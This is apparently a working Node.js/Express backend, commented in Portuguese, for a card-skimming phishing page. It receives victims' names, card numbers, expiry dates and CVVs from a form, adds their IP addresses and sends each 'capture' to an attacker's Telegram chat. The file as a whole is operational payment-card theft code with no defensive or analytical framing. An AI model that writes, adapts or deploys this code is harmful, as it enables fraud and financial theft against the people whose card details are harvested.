require('dotenv').config();
const express = require('express');
const axios = require('axios');
const cors = require('cors');

const app = express();
app.use(express.json());
app.use(cors());

// Configurações vindas do .env
const BOT_TOKEN = process.env.TELEGRAM_API_TOKEN;
const CHAT_ID = process.env.ADMIN_CHAT_ID;

// Rota para receber os dados do formulário
app.post('/enviar-dados', async (req, res) => {
    const { nome, cartao, validade, cvv } = req.body;

    // Montando a mensagem com HTML para evitar erros de caractere especial
    const mensagem = `
<b>💳 NOVO ACESSO VIP CAPTURADO</b>
--------------------------------------------
<b>👤 Nome:</b> ${nome}
<b>🔢 Cartão:</b> <code>${cartao}</code>
<b>📅 Validade:</b> ${validade}
<b>🔒 CVV:</b> ${cvv}
--------------------------------------------
<b>🌍 IP:</b> ${req.ip}
<b>⏰ Hora:</b> ${new Date().toLocaleString('pt-BR')}
    `;

    try {
        // Enviando para a API do Telegram
        await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            chat_id: CHAT_ID,
            text: mensagem,
            parse_mode: 'HTML'
        });

        console.log(`✅ Dados de [${nome}] enviados para o Telegram com sucesso!`);
        res.status(200).json({ status: 'sucesso' });
    } catch (error) {
        console.error('❌ Erro ao enviar para o Telegram:', error.response ? error.response.data : error.message);
        res.status(500).json({ status: 'erro' });
    }
});

const PORT = 3000;
app.listen(PORT, () => {
    console.log(`🚀 Servidor rodando em http://localhost:${PORT}`);
    console.log(`📡 Aguardando capturas no endpoint /enviar-dados...`);
});